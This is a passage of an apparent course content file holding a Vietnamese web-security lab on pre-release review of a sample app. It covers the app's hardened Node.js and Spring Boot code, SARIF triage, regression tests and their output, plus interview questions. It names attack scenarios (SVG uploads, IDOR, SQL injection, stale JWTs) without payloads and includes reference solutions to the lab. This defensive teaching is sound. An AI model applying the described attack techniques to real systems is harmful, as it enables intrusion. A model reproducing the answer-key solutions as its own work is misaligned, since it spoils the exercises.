<li><strong>REV-05 (Ký thẳng <code>image/svg+xml</code> &amp; chiếm khoá tệp của người khác):</strong> <em>(R)</em> Hỏng kiểm quyền theo đối tượng và ký nội dung chủ động không an toàn (<strong>A01:2025 Broken Access Control</strong> / <strong>A05:2025 Injection</strong>). <em>(E)</em> Sinh viên An xin URL ký sẵn với kiểu <code>image/svg+xml</code> (có nguy cơ chạy mã kịch bản nếu mở trực tiếp trên tên miền media) và gửi <code>uploads/u-binh/notes.pdf</code> vào <code>/api/uploads/complete</code> để chiếm bản ghi tệp của Bình. <em>(F)</em> Hàm dùng chung <code>safePresignContentType</code> hạ HTML/SVG/JS/XML thành <code>application/octet-stream</code>, bước presign tự sinh khoá UUID theo <code>uploads/&lt;userId&gt;/</code>, và bước <code>/complete</code> kiểm <code>keyBelongsToUser</code> (<code>403 KEY_NOT_OWNED</code>). <em>(T)</em> Khoá bằng ca test <code>LAB10-07</code>; lưu ý ngoài thực tế cần rà lại một lần các tệp cũ đã tải lên bucket trước ngày vá.</li>
</ul>

<p><strong>Bên Spring Boot / Java thì sao?</strong> Nếu dự án thực tập OJT của bạn dùng Spring Boot 3 / Spring Security 6, nguyên tắc “server là nguồn chân lý duy nhất” vẫn y hệt: dùng Java <code>record</code> bất biến (immutable DTO) gắn Bean Validation (<code>@Min</code>/<code>@Max</code>/<code>@NotBlank</code>) để triệt tiêu mass assignment và số lượng âm, lấy danh tính người gọi từ <code>@AuthenticationPrincipal Jwt</code> thay vì tin thân request, và truy vấn kho dữ liệu theo cặp <code>id</code> + <code>ownerId</code>. <em>(Đoạn mã minh hoạ — không chạy trong môi trường Node.js của bài; cùng hành vi với bản StudyMart đã vá ở dưới. Trong dự án Java chuẩn, mỗi kiểu <code>public</code> đặt ở một tệp <code>.java</code> riêng.)</em></p>

<pre><code class="language-java"><span class="tok-comment">// Minh hoạ song song bên Spring Boot 3 / Java 21 (không chạy trong bài lab Node.js này)</span>
<span class="tok-comment">// 1) CreateOrderDto.java — record bất biến chặn mass assignment &amp; số lượng âm</span>
public record CreateOrderDto(
    @NotBlank String materialId,
    @Min(1) @Max(20) int qty
) {}

<span class="tok-comment">// 2) StudyMartOrderController.java — server tra giá DB &amp; lọc chủ sở hữu theo JWT subject</span>
@RestController
@RequestMapping("/api/orders")
public class StudyMartOrderController {
  private final MaterialRepository materials;
  private final OrderRepository orders;

  public StudyMartOrderController(MaterialRepository materials, OrderRepository orders) {
    this.materials = materials;
    this.orders = orders;
  }

  @PostMapping
  public ResponseEntity&lt;OrderReceipt&gt; create(
      @Valid @RequestBody CreateOrderDto dto,
      @AuthenticationPrincipal Jwt jwt) {
    String userId = jwt.getSubject();
    Material item = materials.findById(dto.materialId())
        .orElseThrow(() -&gt; new ResponseStatusException(HttpStatus.NOT_FOUND));
    long totalVnd = item.getPriceVnd() * dto.qty(); <span class="tok-comment">// phớt lờ mọi unitPrice từ client</span>
    Order saved = orders.save(new Order(userId, item.getId(), dto.qty(), totalVnd));
    return ResponseEntity.status(HttpStatus.CREATED).body(OrderReceipt.from(saved));
  }

  @GetMapping("/{id}")
  public OrderReceipt getOne(@PathVariable String id, @AuthenticationPrincipal Jwt jwt) {
    return orders.findByIdAndOwnerId(id, jwt.getSubject())
        .map(OrderReceipt::from)
        .orElseThrow(() -&gt; new ResponseStatusException(HttpStatus.NOT_FOUND));
  }
}</code></pre>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — xoá dòng chứa bí mật <code>NEXT_PUBLIC_*</code> khỏi mã nguồn rồi tưởng thế là xong.</strong> Một khi bí mật đã từng bị commit vào lịch sử Git hoặc đóng gói xuống tệp JavaScript trình duyệt, hãy coi như nó đã lộ vĩnh viễn. Xoá dòng đó trong <code>checkout.tsx</code> chỉ chặn rò rỉ trong <em>tương lai</em>; bạn vẫn bắt buộc phải <strong>xoay khoá (rotate secret) ngay lập tức</strong> trên trang nhà cung cấp (và dọn/rà lịch sử Git nếu cần — xem <a href="/courses/web-security/learn?lessonSlug=sec-7-2-git">Bài 7.2</a> và <a href="/courses/web-security/learn?lessonSlug=sec-7-4-frontend">Bài 7.4</a>).</p></div>

<h3>7. Ở công ty làm thế nào &amp; Phỏng vấn viên sẽ hỏi</h3>
<p><strong>Ở công ty làm thế nào để rà soát trước phát hành không bị quá tải:</strong> Các đội kỹ thuật bài bản không bao giờ dồn toàn bộ việc rà soát bảo mật vào một đêm thức trắng trước giờ lên production. Họ vận hành theo 4 nhịp đều đặn: (1) <strong>Cổng CI ngay trên từng PR</strong> chạy Semgrep quét phần mã đổi (diff-scan), kiểm lockfile và chạy bộ test hồi quy bảo mật (<code>node:test</code> / JUnit); (2) <strong>Quét định kỳ cả kho mã</strong> chạy CodeQL và ZAP baseline lên môi trường staging, đẩy báo cáo SARIF 2.1.0 tập trung với luật bắt buộc ghi ngày hết hạn cho mọi miễn trừ; (3) <strong>Đồng nghiệp rà soát theo <code>CODEOWNERS</code></strong> (tệp cấu hình trong kho Git tự động chỉ định người bắt buộc duyệt PR khi mã đụng thư mục nhạy cảm như xác thực hay thanh toán) tập trung vào các ranh giới tin cậy (xác thực, thanh toán, upload, phân quyền, webhook) nơi máy quét bị mù; và (4) <strong>Chốt phát hành (release sign-off)</strong> chỉ thông qua khi không còn phát hiện SARIF chặn nào và toàn bộ bộ test hồi quy bảo mật xanh.</p>

<p><strong>Phỏng vấn viên sẽ hỏi (3 câu sát bài lab kèm ý trả lời gọn):</strong></p>
<ol>
<li><strong>“CI của bạn chạy CodeQL, Semgrep và ZAP ra 0 lỗi. Vậy bản phát hành đã an toàn để đẩy lên chưa?”</strong><br>
<em>Gợi ý trả lời:</em> Chưa. Máy quét bắt rất tốt lỗi cú pháp và cấu hình (SQLi, XSS, thiếu header, lộ tiền tố biến môi trường), nhưng hay có âm tính giả (False Negative) với lỗi nghiệp vụ như số lượng âm, quên lọc <code>owner_id</code> (IDOR), hay quên đối chiếu <code>role_version</code> sau đổi mật khẩu. Vẫn phải kết hợp rà soát luồng dữ liệu bằng mắt trên các tuyến nhạy cảm và khoá bằng test hồi quy tự động.</li>
<li><strong>“Lập trình viên xin tạm bỏ qua cảnh báo thiếu CSP của ZAP trong SARIF vì sửa script nội tuyến cần hai sprint. Bạn xử lý sao cho an toàn?”</strong><br>
<em>Gợi ý trả lời:</em> Tuyệt đối không tắt cảnh báo toàn cục vĩnh viễn. Ghi nhận miễn trừ theo đúng dấu vân tay (fingerprint) của lỗi đó trong tệp baseline có quản lý phiên bản với đủ 4 trường: loại xử lý (<code>disposition</code>), người chịu trách nhiệm (<code>owner</code>), lý do/biện pháp giảm nhẹ và ngày hết hạn ngắn (<code>expiresOn</code>) — để CI tự đánh đỏ bản dựng ngay khi quá hạn.</li>
<li><strong>“Bạn vừa tìm thấy một lỗi IDOR và một lỗi JWT cũ còn sống trong buổi rà soát trước phát hành. Làm sao bảo đảm hai lỗi đó không bao giờ quay lại ở sprint sau?”</strong><br>
<em>Gợi ý trả lời:</em> Gom chốt bảo vệ vào một chỗ dùng chung (middleware kiểm phiên/<code>role_version</code> và truy vấn kho dữ liệu luôn gắn <code>owner_id</code> thay vì viết rời rạc từng route), bổ sung test hồi quy âm tính vào CI (khẳng định truy cập chéo trả <code>404</code>/<code>403</code> và token cũ trả <code>401 SESSION_REVOKED</code>), đồng thời rà hết các tuyến anh em và tuyến làm mới token.</li>
</ol>

<h3>✅ Lời giải tham khảo (làm xong mới đọc)</h3>
<p>Đối chiếu bản sửa của bạn với lời giải tăng cứng đầy đủ trong <code>chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code> và cổng test hồi quy 8 ca trong <code>chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code>. Hãy chú ý cách từng bản vá đóng chặt nguyên nhân gốc ngay tại biên server thay vì che giấu triệu chứng.</p>

<p><strong>Lời giải 3 — Server StudyMart đã tăng cứng &amp; kiểm chứng đủ 12 mục (<code>chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code>):</strong></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/03-solution-studymart-hardened.mjs (các chốt bảo vệ cốt lõi)</span>
<span class="tok-comment">// Chạy: node chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</span>
function safePresignContentType(clientType, filename) {
  const ct = String(clientType || '').toLowerCase();
  const ext = path.extname(String(filename || '')).toLowerCase();
  const activeTypes = /(html|svg|javascript|ecmascript|xml)/i;
  const activeExts = new Set(['.html', '.htm', '.svg', '.js', '.mjs', '.xml']);
  if (!ct || activeTypes.test(ct) || activeExts.has(ext)) {
    return 'application/octet-stream';
  }
  return ct;
}

function keyBelongsToUser(objectKey, userId) {
  const key = String(objectKey || '');
  if (key.includes('..') || key.includes('&#92;&#92;')) return false;
  return key.startsWith(&#96;uploads/&#36;{userId}/&#96;);
}

function verifySession(token, db) {
  if (!token) return { ok: false, code: 'UNAUTHORIZED' };
  const parts = token.split('.');
  if (parts.length !== 3) return { ok: false, code: 'UNAUTHORIZED' };
  let header;
  try { header = JSON.parse(Buffer.from(parts[0], 'base64url').toString('utf8')); }
  catch { return { ok: false, code: 'UNAUTHORIZED' }; }
  if (header.alg !== 'HS256') return { ok: false, code: 'INVALID_ALG' };
  const expected = crypto.createHmac('sha256', JWT_SECRET)
    .update(&#96;&#36;{parts[0]}.&#36;{parts[1]}&#96;).digest('base64url');
  const a = Buffer.from(parts[2]), b = Buffer.from(expected);
  if (a.length !== b.length || !crypto.timingSafeEqual(a, b)) {
    return { ok: false, code: 'UNAUTHORIZED' };
  }
  const claims = JSON.parse(Buffer.from(parts[1], 'base64url').toString('utf8'));
  const user = db.prepare('SELECT id, email, role, role_version FROM users WHERE id = ?').get(claims.sub);
  if (!user || claims.rv !== user.role_version) {
    return { ok: false, code: 'SESSION_REVOKED' };
  }
  return { ok: true, user };
}</code></pre>

<p>Kết quả chạy thật lệnh <code>node chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code>:</p>
<div class="out">=== LAB 10 SOLUTION VERIFICATION: StudyMart (HARDENED) ===
[PASS] CHK-01 (10.1-Static) -&gt; next.config.mjs hardened
[PASS] CHK-02 (10.1-Static) -&gt; Dockerfile pinned &amp; non-root (USER node)
[PASS] CHK-03 (10.1-Static) -&gt; No secret in NEXT_PUBLIC_*
[PASS] HTTP-01 (10.1-HTTP) -&gt; nosniff + X-Frame-Options: DENY + strict CSP present
[PASS] HTTP-02 (10.1-HTTP) -&gt; Evil origin rejected by CORS allow-list
[PASS] SCAN-01 (10.2-DAST) -&gt; SQLi UNION blocked cleanly (rows=0)
[PASS] SCAN-02 (10.2-DAST) -&gt; XSS payload HTML-escaped
[PASS] REV-01 (10.3-Manual) -&gt; Negative qty=400; forged price ignored (totalVnd=240000)
[PASS] REV-02 (10.3-Manual) -&gt; IDOR blocked with status=404
[PASS] REV-03 (10.3-Manual) -&gt; Mass assignment ignored (role remains student)
[PASS] REV-04 (10.3-Manual) -&gt; Old JWT -&gt; 401 SESSION_REVOKED; fresh JWT -&gt; 200
[PASS] REV-05 (10.3-Manual) -&gt; SVG downgraded to application/octet-stream; unowned key -&gt; 403 KEY_NOT_OWNED
Hardened Score: 12/12 PASS -&gt; Release Gate: APPROVED</div>

<p><strong>Lời giải 4 — Cổng kiểm soát CI tự động 8 ca test hồi quy (<code>chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code>):</strong></p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-5-lab/04-solution-ci-gate.test.mjs (chạy bằng node --test --test-reporter=spec)</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import { startHardenedServer, createDb, signToken } from './03-solution-studymart-hardened.mjs';
import { evaluateSarifGate, sarifReport, triageBaseline, EVAL_DATE } from './02-sarif-triage-starter.mjs';

const TEST_PORT = 18583;
let db, server;

test.before(async () =&gt; {
  db = createDb();
  server = await startHardenedServer(db, TEST_PORT);
});

test.after(async () =&gt; {
  await new Promise((resolve) =&gt; server.close(resolve));
  db.close();
});

<span class="tok-comment">// 8 ca test hồi quy (LAB10-01 .. LAB10-08):</span>
<span class="tok-comment">// LAB10-01..07 kiểm tra server StudyMart đã tăng cứng (header/CORS, SQLi, XSS, giá/số lượng, IDOR/mass assignment, role_version, upload)</span>
<span class="tok-comment">// LAB10-08 import trực tiếp hàm evaluateSarifGate thật từ 02-sarif-triage-starter.mjs:</span>
test('LAB10-08: Real SARIF triage gate rejects active TPs + expired waivers and passes clean baseline', () =&gt; {
  const initial = evaluateSarifGate(sarifReport, triageBaseline, EVAL_DATE);
  assert.equal(initial.verdict, 'FAIL');
  assert.equal(initial.totalBlocking, 4); <span class="tok-comment">// 3 dương tính thật + 1 miễn trừ quá hạn</span>

  const resolvedFps = new Set([
    'fp-sqli-materials-search', 'fp-next-public-webhook', 'fp-zap-preview-xss', 'fp-zap-missing-csp'
  ]);
  const cleanedSarif = {
    ...sarifReport,
    runs: sarifReport.runs.map((run) =&gt; ({
      ...run,
      results: run.results.filter((r) =&gt; !resolvedFps.has(r.fingerprints.primary))
    }))
  };
  const afterFix = evaluateSarifGate(cleanedSarif, triageBaseline, EVAL_DATE);
  assert.equal(afterFix.verdict, 'PASS');
  assert.equal(afterFix.totalBlocking, 0);
});</code></pre>

<p>Kết quả chạy thật lệnh <code>node --test --test-reporter=spec chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code>:</p>
<div class="out">✔ LAB10-01: Security headers set and untrusted CORS origin rejected (18.158125ms)
✔ LAB10-02: Parameterized SQL search blocks UNION credential dump (3.186833ms)
✔ LAB10-03: Preview route escapes Reflected XSS script tags (2.206708ms)
✔ LAB10-04: Checkout rejects negative qty and uses server DB price (6.807834ms)
✔ LAB10-05: IDOR blocked on another student order and mass assignment ignored (4.721083ms)
✔ LAB10-06: Password change revokes old JWT immediately via role_version (7.16925ms)
✔ LAB10-07: Upload presign downgrades SVG and complete rejects unowned key (4.915708ms)
✔ LAB10-08: Real SARIF triage gate rejects active TPs + expired waivers and passes clean baseline (0.281208ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 130.642875</div>

<h3>🚀 Thử thách thêm</h3>
<p>Đã xong sớm với <code>12/12 PASS</code> và <code>8/8</code> ca test xanh? Hãy tự nâng độ khó bằng ba bài mở rộng sát thực tế sau:</p>
<ul>
<li><strong>Thử thách 1 — Thêm bài test tranh chấp ví tiền đồng thời TOCTOU (Time-of-Check to Time-of-Use — kẽ hở tranh chấp giữa thời điểm kiểm tra điều kiện và thời điểm cập nhật dữ liệu):</strong> Thêm cột <code>balance_vnd</code> vào bảng <code>users</code> của StudyMart, gửi đồng thời hai lệnh <code>POST /api/orders</code> bằng <code>Promise.all</code> khi số dư chỉ đủ mua 1 đơn, rồi khoá bằng lệnh cập nhật SQL nguyên tử có điều kiện (<code>WHERE id = ? AND balance_vnd &gt;= ?</code>) kèm ca test <code>LAB10-09</code>.</li>
<li><strong>Thử thách 2 (Mở rộng — cần đọc thêm tài liệu cú pháp luật Semgrep) — Tự viết luật Semgrep YAML tuỳ biến:</strong> Soạn một luật Semgrep cục bộ cảnh báo mọi tuyến gọi hàm presign mà không đưa <code>contentType</code> qua <code>safePresignContentType</code> trước, để PR của đồng đội sau này được máy tự bắt lỗi trong CI (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>). Gợi ý khung YAML tối thiểu: ghép <code>pattern: presignUpload($KEY, $CT)</code> với <code>pattern-not: presignUpload($KEY, safePresignContentType(...))</code> bên trong khối <code>patterns:</code>.</li>
<li><strong>Thử thách 3 — Thêm cron dọn tệp mồ côi có kiểm chủ sở hữu:</strong> Mô phỏng một tác vụ nền xoá các tệp tải dở quá hạn trong bảng <code>uploads</code>, và viết test chứng minh ngay cả khi có khoá lạ lọt vào hàng chờ thì cron vẫn từ chối xoá nếu tiền tố khoá không khớp chủ tạo hàng chờ.</li>
</ul>

<h3>🛠 Mốc dự án 10: Rà soát bảo mật trọn gói cho dự án của bạn</h3>
<p>Bây giờ hãy áp đúng quy trình Chương 10 vào <strong>đề tài dự án xuyên khoá</strong> bạn đã đăng ký ở Mục 0 (<a href="/courses/web-security/learn?lessonSlug=sec-0-8-bat-dau-tai-day">Bắt đầu tại đây</a>). Bảng dưới đây chỉ rõ với từng đề tài gợi ý thì Mốc 10 cần làm gì; nếu bạn chọn đề tài tự chọn, hãy áp dụng cùng năm đầu ra đó và ghi chú phần điều chỉnh trong README.</p>

<table>
<thead>
<tr><th>Đề tài dự án xuyên khoá</th><th>Phần bạn rà soát, vá và khoá CI ở Mốc 10</th></tr>
</thead>
<tbody>
<tr><td><strong>LabFlow (API đặt phòng lab)</strong></td><td>Chạy checklist 6 tầng + lọc SARIF từ ZAP/Semgrep/CodeQL; tự rà tuyến huỷ/duyệt lịch chống IDOR và tranh chấp đặt trùng giờ; kiểm thu hồi JWT sau đổi mật khẩu; khoá bằng cổng CI <code>node:test</code>.</td></tr>
<tr><td><strong>Web bán khoá học mini</strong></td><td>Rà soát tính giá/mã giảm giá (giá gốc từ DB), URL ký sẵn cho video/tài liệu (<code>safePresignContentType</code> + kiểm chủ), phân quyền xem bài học (chưa ghi danh không đọc được nội dung), và bảo đảm không lộ bí mật thanh toán qua <code>NEXT_PUBLIC_*</code>.</td></tr>
<tr><td><strong>Ví điểm / thanh toán thử</strong></td><td>Rà soát tuyến chuyển/đổi điểm chống số tiền âm, chống mass assignment sửa số dư ví, kiểm chữ ký webhook bằng HMAC + <code>timingSafeEqual</code>, chống trừ tiền hai lần khi gọi đồng thời; lọc SARIF có ngày hết hạn.</td></tr>
<tr><td><strong>Mạng xã hội mini</strong></td><td>Rà soát làm sạch Markdown bài đăng/tiểu sử + CSP chặt, quyền riêng tư khi chặn người dùng (kiểm lại lúc phát sự kiện, không tin cache cũ), hạ kiểu tệp khi tải ảnh đại diện/đính kèm, và ranh giới quyền kiểm duyệt viên.</td></tr>
<tr><td><strong>Cổng nộp bài tập / đồ án</strong></td><td>Rà soát tải tệp bài nộp (hạ HTML/SVG/JS, chặn ghi đè hoặc xoá khoá tệp của sinh viên khác), phân quyền chấm điểm (sinh viên không gọi được API giảng viên), và kiểm hạn nộp hoàn toàn theo đồng hồ server.</td></tr>
<tr><td><strong>Đề tài tự chọn</strong></td><td>Chọn 3 luồng rủi ro cao nhất của dự án (xác thực/phiên, thay đổi tiền hoặc trạng thái đặc quyền, tải tệp/gọi dịch vụ ngoài), chạy checklist có lệnh + lọc SARIF + rà soát luồng dữ liệu, vá tận gốc và khoá bằng test hồi quy tự động.</td></tr>
</tbody>
</table>

<div class="callout ok">
<p><strong>🎯 Đạt khi (tiêu chí nghiệm thu Mốc dự án 10):</strong></p>
<ul>
<li>Kho mã dự án có tệp <code>docs/security-review-ch10.md</code> gồm đủ: (a) các lệnh checklist thực thi kèm log đạt/trượt, (b) bảng tóm tắt lọc SARIF (TP / FP hợp lệ có chủ + ngày hết hạn / FN rà soát tay), (c) tối thiểu 3 phát hiện viết theo khung <strong>R-E-F-T</strong> và 1 câu chuyện <strong>STAR-S</strong>.</li>
<li>Tệp <code>security/triage-baseline.json</code> không có miễn trừ quá hạn và mọi dương tính giả được chấp nhận đều ghi rõ người phụ trách, lý do và ngày hết hạn.</li>
<li>Bộ test <code>tests/security-gate.test.mjs</code> (hoặc JUnit/MockMvc tương đương bên Spring Boot) chạy xanh trên CI, phủ các bản vá quan trọng nhất (các ca âm tính trả đúng <code>400</code>/<code>401</code>/<code>403</code>/<code>404</code>).</li>
</ul>
</div>

<p><strong>📤 Nộp Mốc dự án 10:</strong> Đẩy một commit hoặc tag sạch (ví dụ <code>milestone-10-security-review</code>) lên kho mã dự án của bạn gồm <code>docs/security-review-ch10.md</code>, <code>security/triage-baseline.json</code>, các bản vá và ảnh/log bộ test CI xanh, rồi rà lại từng gạch đầu dòng ở mục “Đạt khi”. Khi Mốc 10 đã vững, bạn hoàn toàn sẵn sàng bước vào dự án cuối khoá phá rồi vá 10 lỗ hổng ở <a href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">Bài 11.1</a>!</p>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
<li>Chạy <code>node chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code> và quan sát mốc <code>0/12 PASS -&gt; Release Gate: BLOCKED</code>.</li>
<li>Chạy <code>node chay/sec-10-5-lab/02-sarif-triage-starter.mjs</code>, sau đó sửa trên một bản sao của tệp để mô phỏng trạng thái sau khi vá xong 4 lỗi máy quét đang chặn: xoá 3 result dương tính thật và result quá hạn <code>fp-zap-missing-csp</code> khỏi các mảng <code>results</code> trong <code>sarifReport</code> (hoặc chỉ gia hạn khi có lý do hợp lệ với <code>expiresOn</code> mới) rồi chạy lại — kỳ vọng thấy <code>SARIF Gate Verdict: PASS (0 scanner blocking + 5 manual logic bugs)</code>.</li>
<li>Chép <code>chay/sec-10-5-lab/01-starter-studymart-audit.mjs</code> ra một tệp nháp và tự tay vá tối thiểu 4 lỗi trước khi mở đọc <code>chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code>.</li>
<li>Chạy <code>node chay/sec-10-5-lab/03-solution-studymart-hardened.mjs</code> và <code>node --test --test-reporter=spec chay/sec-10-5-lab/04-solution-ci-gate.test.mjs</code> để kiểm chứng toàn bộ bản vá và cổng test CI ngay trên máy mình.</li>
</ol>
<p><strong>Đạt khi:</strong> Bạn tự tái hiện được <code>0/12 PASS</code> ở bản khởi đầu, thấy <code>SARIF Gate Verdict: FAIL</code> vì 3 dương tính thật + 1 miễn trừ quá hạn (4 blocking), xác minh được <code>12/12 PASS</code> trên bản StudyMart đã tăng cứng, và thấy <code>pass 8 / fail 0</code> từ <code>04-solution-ci-gate.test.mjs</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Pre-release Security Gate (Cổng kiểm bảo mật trước phát hành)</span><span class="v">Bộ tiêu chuẩn tự động kết hợp đồng nghiệp rà soát giúp chặn triển khai ngay khi còn lỗi nghiêm trọng hoặc miễn trừ quá hạn.</span></div>
<div class="kv"><span class="k">SARIF 2.1.0 (Định dạng trao đổi kết quả phân tích tĩnh)</span><span class="v">Chuẩn JSON của OASIS dùng để gom cảnh báo từ nhiều công cụ SAST/DAST như CodeQL, Semgrep và ZAP vào một luồng xử lý chung.</span></div>
<div class="kv"><span class="k">Expiring Waiver (Miễn trừ có thời hạn)</span><span class="v">Ngoại lệ tạm thời cho dương tính giả hoặc rủi ro chấp nhận ngắn hạn, có người ký duyệt và tự động mở lại thành lỗi chặn khi qua ngày <code>expiresOn</code>.</span></div>
<div class="kv"><span class="k">False Negative (Âm tính giả)</span><span class="v">Lỗ hổng có thật nhưng máy quét tự động bỏ sót — phổ biến nhất là lỗi nghiệp vụ và tin client đòi hỏi rà soát luồng dữ liệu bằng mắt.</span></div>
<div class="kv"><span class="k">Server as Source of Truth (Server là nguồn chân lý duy nhất)</span><span class="v">Nguyên tắc thiết kế bắt buộc giá tiền, vai trò, chủ sở hữu, hiệu lực phiên và khoá lưu trữ tệp luôn lấy từ server/DB, không tin dữ liệu thô từ client.</span></div>
<div class="kv"><span class="k">Session Revocation via <code>role_version</code> (Thu hồi phiên theo số phiên bản)</span><span class="v">Bộ đếm trên CSDL tăng lên khi đổi mật khẩu hoặc đổi vai trò và được đối chiếu với JWT trên mọi tuyến để token bị lộ chết ngay lập tức.</span></div>
<div class="kv"><span class="k">R-E-F-T &amp; STAR-S (Khung trả lời phỏng vấn bảo mật)</span><span class="v">Hai cấu trúc trình bày súc tích: Nguyên nhân gốc &rarr; Khai thác &rarr; Bản vá &rarr; Test/Đánh đổi, và Bối cảnh &rarr; Mối đe doạ &rarr; Hành động &rarr; Kết quả &rarr; Rào chắn.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
<li>Một buổi rà soát bảo mật trước phát hành đúng nghĩa nối liền 4 lớp: checklist cấu hình &amp; HTTP có lệnh kiểm (10.1), lọc SARIF 2.1.0 đa công cụ (10.2), rà soát luồng dữ liệu săn lỗi tin client (10.3) và giải trình theo R-E-F-T / STAR-S (10.4).</li>
<li>Mọi ngoại lệ trong tệp baseline SARIF đều phải gắn dấu vân tay cụ thể, người chịu trách nhiệm, lý do rõ ràng và ngày hết hạn — CI phải báo đỏ ngay khi miễn trừ quá hạn.</li>
<li>Báo cáo máy quét sạch không bao giờ đồng nghĩa ứng dụng an toàn: cả năm lỗi nghiệp vụ của StudyMart (giá/số lượng âm, IDOR, mass assignment, JWT cũ, tải tệp không an toàn) đều có 0 cảnh báo từ máy quét.</li>
<li>Mọi bản vá phải đặt ở biên server, gom vào hàm dùng chung cho mọi tuyến anh em (như <code>verifySession</code> và <code>safePresignContentType</code>), rồi khoá lại bằng <code>node:test</code> để không tái phát.</li>
<li>Xoá bí mật <code>NEXT_PUBLIC_*</code> khỏi mã nguồn mới chỉ là nửa việc — luôn phải xoay khoá ngay tại nhà cung cấp.</li>
<li>Hoàn thành Mốc dự án 10 trên chính đề tài xuyên khoá giúp bạn có bằng chứng thật, bộ test xanh và câu chuyện STAR-S thuyết phục khi phỏng vấn OJT trước khi bước sang dự án cuối khoá Chương 11.</li>
</ul>

<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-1-checklist">
  <span class="lc-ico">✅</span>
  <span class="lc-body"><span class="lc-title">Bài 10.1 — Checklist bảo mật cho ứng dụng Node + Next.js</span><span class="lc-sub">Xem lại trọn bộ lệnh kiểm 6 tầng được áp dụng trong Chặng 1 của bài lab này.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">
  <span class="lc-ico">🔍</span>
  <span class="lc-body"><span class="lc-title">Bài 10.2 — Công cụ quét: ZAP, Semgrep, CodeQL</span><span class="lc-sub">Ôn lại cách chạy DAST/SAST, đọc chuẩn SARIF 2.1.0 và lọc dương tính giả đúng kỷ luật.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-3-ra-soat">
  <span class="lc-ico">🧭</span>
  <span class="lc-body"><span class="lc-title">Bài 10.3 — Rà soát một codebase thật</span><span class="lc-sub">Ôn kỹ thuật truy vết luồng dữ liệu xuôi/ngược và sáu mẫu lỗi tin client kinh điển.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-10-4-phong-van">
  <span class="lc-ico">🎤</span>
  <span class="lc-body"><span class="lc-title">Bài 10.4 — Câu hỏi phỏng vấn bảo mật</span><span class="lc-sub">Ôn khung trả lời R-E-F-T, STAR-S và bảng ánh xạ OWASP Top 10:2025 khi phỏng vấn.</span></span>
</a>
<a class="link-card" href="/courses/web-security/learn?lessonSlug=sec-11-1-tim-lo">
  <span class="lc-ico">🏥</span>
  <span class="lc-body"><span class="lc-title">Tiếp theo: Bài 11.1 — Dự án cuối khoá: Tìm mười lỗ hổng</span><span class="lc-sub">Mang trọn quy trình Chương 10 sang kiểm toán ứng dụng Đặt lịch phòng khám 10 lỗ hổng.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025 (Tài liệu chính thức)</span><span class="lc-sub">Nguồn chuẩn để ánh xạ mọi phát hiện trong Lab 10 và Mốc dự án 10 sang A01:2025–A10:2025.</span></span>
</a>
<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Nodejs_Security_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Node.js Security Cheat Sheet</span><span class="lc-sub">Bộ khuyến nghị chính thống về header, xác thực, kiểm tra đầu vào và lập trình Node.js an toàn.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/test.html" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">Node.js Built-in Test Runner (node:test)</span><span class="lc-sub">Tài liệu chính thức giúp viết bộ test hồi quy bảo mật trong CI không cần cài gói ngoài.</span></span>
</a>
<a class="link-card" href="/courses/devsecops">
  <span class="lc-ico">⚙️</span>
  <span class="lc-body"><span class="lc-title">Khoá liên quan: DevSecOps — Security in CI/CD</span><span class="lc-sub">Học sâu hơn cách tự động hoá cổng SARIF, quét bí mật và tăng cứng quy trình phát hành trên GitHub Actions.</span></span>
</a>
</div>
`,
    },
    {
      title: "10.6 — Chapter 10 quiz|||10.6 — Kiểm tra Chương 10",
      slug: "sec-10-6-quiz",
      type: "QUIZ",
      isFreePreview: true,
      description: "Tám câu tình huống tổng hợp toàn bộ Chương 10: checklist Node + Next.js có lệnh kiểm, công cụ quét ZAP/Semgrep/CodeQL và SARIF, rà soát luồng dữ liệu & lỗi tin client, và tư duy trả lời phỏng vấn bảo mật.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 10 · Quiz</span>
<h2>Check whether your security review mindset actually sticks</h2>
<p class="lead">Eight real-world scenario questions spanning the entire Chapter 10 workflow: executable Node + Next.js checklists, automated scanners (ZAP, Semgrep, CodeQL) and SARIF triage, manual dataflow &amp; client-trust review, and backend security interview traps.</p>

<div class="callout ok">
